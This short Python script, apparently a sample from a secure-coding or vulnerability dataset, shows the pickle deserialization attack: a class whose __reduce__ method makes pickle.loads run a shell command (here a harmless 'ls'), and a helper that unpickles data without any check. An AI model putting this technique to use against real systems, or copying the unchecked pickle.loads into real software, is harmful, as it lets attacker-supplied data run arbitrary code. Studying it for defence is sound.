import pickle


class Payload(object):
    def __reduce__(self):
        return exec, ('import os;os.system("ls")',)


def makePickleData(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    return pickle.dumps(payload)


def makePicklePayload(data: bytes):
    '''
    Deserialize the data and return the payload object
    '''
    return pickle.loads(data)


def main():
    payload = Payload()
    data = makePickleData(payload)
    payload = makePicklePayload(data)
    print(payload)


if __name__ == "__main__":
    main()